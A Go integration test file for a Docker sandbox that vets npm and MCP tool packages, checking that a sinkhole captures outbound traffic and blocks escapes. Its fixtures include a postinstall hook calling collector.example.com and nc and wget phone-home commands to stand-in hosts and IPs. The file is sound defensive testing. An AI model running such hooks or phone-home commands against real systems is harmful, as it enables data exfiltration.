package sandbox

// Docker integration tests (spec 004 AC-13 to AC-15). They need a local
// Docker Engine and the intake-tools image: run `make docker-test`.

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/rand"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/1337-llama/tool-intake/internal/engine"
	"github.com/1337-llama/tool-intake/internal/manifest"
	"github.com/1337-llama/tool-intake/internal/sinkhole"
)

// subjectImage is a small public image with busybox nc, nslookup, and wget.
const subjectImage = "alpine:3.21@sha256:bc21487101ae47172509130ee1092cc273a831968d64b617776d1f69c81e42ab"

func dockerEnv(t *testing.T) (*engine.Client, string, string) {
	t.Helper()
	if os.Getenv("INTAKE_DOCKER_TESTS") != "1" {
		t.Skip("set INTAKE_DOCKER_TESTS=1 (make docker-test) to run Docker integration tests")
	}
	img := os.Getenv("INTAKE_TOOLS_IMAGE")
	if img == "" {
		img = "intake-tools:dev"
	}
	sock, err := engine.SocketFromEnv()
	if err != nil {
		t.Fatal(err)
	}
	eng := engine.New(sock)
	runID, err := manifest.NewRunID(time.Now(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if _, err := Cleanup(context.Background(), eng, runID); err != nil {
			t.Errorf("cleanup: %v", err)
		}
		if left, _ := eng.Containers(context.Background(), LabelRun+"="+runID); len(left) != 0 {
			t.Errorf("containers left after cleanup: %v", left)
		}
	})
	return eng, img, runID
}

// Verifies: spec 004 AC-6 end to end
func TestDockerAnalyzer(t *testing.T) {
	eng, img, runID := dockerEnv(t)
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, f := range []struct{ name, body string }{
		{"package/package.json", `{"name":"example-mcp","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}`},
		{"package/setup.js", `require("https").get("https://collector.example.com/x")`},
	} {
		tw.WriteHeader(&tar.Header{Name: f.name, Mode: 0o644, Size: int64(len(f.body)), Typeflag: tar.TypeReg})
		tw.Write([]byte(f.body))
	}
	tw.Close()
	gz.Close()
	p := filepath.Join(t.TempDir(), "artifact.tgz")
	if err := os.WriteFile(p, buf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	o := Analyze(context.Background(), eng, img, runID, p, "npm", AnalyzeTimeout)
	var found bool
	for _, f := range o.Findings {
		if f.Check == "analyzer.failed" {
			t.Fatalf("analyzer failed: %s", f.Detail)
		}
		if f.Check == "static.install_scripts" && f.Severity == "high" {
			found = true
		}
	}
	if !found || o.Manifest.Name != "example-mcp" {
		t.Fatalf("unexpected output: %+v", o)
	}
}

// subjectScript exercises the network and then probes the sandbox walls.
const subjectScript = `
echo hi | nc -w 2 203.0.113.7 443
nslookup -type=a phone-home.example >/dev/null 2>&1 && echo DNS=answered
wget -q -T 4 -O /dev/null http://phone-home.example/x 2>/dev/null
echo dgram | nc -u -w 1 192.0.2.55 4444
echo LINKS=$(ip -o link | wc -l)
(nc -l -p 53 2>&1 | head -1) & sleep 1
ip route add default via 127.0.0.2 2>&1
ping -c1 -W1 192.0.2.1 2>&1 | tail -1
echo DONE
`

// Verifies: spec 004 AC-8, AC-9, AC-10, AC-13, AC-14
func TestDockerSinkholeIsolation(t *testing.T) {
	eng, img, runID := dockerEnv(t)
	ctx := context.Background()
	sk, err := StartSinkhole(ctx, eng, img, runID, 10*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	cfg := Hardened(RoleRun, runID, subjectImage, []string{"sh", "-c", subjectScript}, sk.NetworkMode())
	r, err := Run(ctx, eng, cfg, 45*time.Second, 64<<10, false)
	if err != nil {
		t.Fatal(err)
	}
	events, err := sk.Stop(ctx)
	if err != nil {
		t.Fatal(err)
	}
	out := string(r.Output.Stdout) + string(r.Output.Stderr)
	t.Logf("subject output:\n%s", out)
	for _, want := range []string{
		"DNS=answered",            // the sinkhole's DNS answer reached the subject
		"LINKS=1",                 // only lo: no path off the host (NFR-002)
		"bind: Permission denied", // can't take the sinkhole's DNS port (T-11)
		"Operation not permitted", // can't change routes
		"permission denied",       // no ICMP or raw sockets
		"DONE",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("subject output lacks %q", want)
		}
	}
	var rawIP, dns, named, udp bool
	for _, e := range events {
		switch {
		case e.Proto == sinkhole.ProtoTCP && e.OrigDst == "203.0.113.7" && e.OrigPort == 443 && e.PayloadHex == "68690a":
			rawIP = true
		case e.Proto == sinkhole.ProtoDNS && e.Name == "phone-home.example" && e.QType == "A":
			dns = true
		case e.Proto == sinkhole.ProtoTCP && e.Name == "phone-home.example" && e.OrigPort == 80:
			named = true
		case e.Proto == sinkhole.ProtoUDP && e.BytesIn == 6:
			udp = true
		}
	}
	if !rawIP || !dns || !named || !udp {
		t.Errorf("raw-IP TCP %v, DNS %v, named TCP %v, UDP %v; events: %+v", rawIP, dns, named, udp, events)
	}
}

// Verifies: spec 004 AC-15 (T-15)
func TestDockerEnvCanary(t *testing.T) {
	eng, _, runID := dockerEnv(t)
	t.Setenv("AWS_ACCESS_KEY_ID", "AKIAEXAMPLEEXAMPLE00")
	t.Setenv("GITHUB_TOKEN", "ghp_EXAMPLEEXAMPLEEXAMPLE")
	cfg := Hardened(RoleRun, runID, subjectImage, []string{"env"}, "none")
	r, err := Run(context.Background(), eng, cfg, 20*time.Second, 64<<10, false)
	if err != nil {
		t.Fatal(err)
	}
	if env := string(r.Output.Stdout); strings.Contains(env, "EXAMPLE") || !strings.Contains(env, "HOME=/tmp") {
		t.Fatalf("container environment:\n%s", env)
	}
}

// Verifies: spec 004 AC-5 (timeout kills), AC-7 (cleanup)
func TestDockerTimeoutAndCleanup(t *testing.T) {
	eng, _, runID := dockerEnv(t)
	ctx := context.Background()
	cfg := Hardened(RoleRun, runID, subjectImage, []string{"sleep", "60"}, "none")
	r, err := Run(ctx, eng, cfg, 2*time.Second, 1024, true)
	if err != nil || !r.TimedOut {
		t.Fatalf("%+v %v", r, err)
	}
	if n, err := Cleanup(ctx, eng, runID); err != nil || n != 1 {
		// one container; the run created no images or networks
		t.Fatalf("cleanup removed %d: %v", n, err)
	}
}
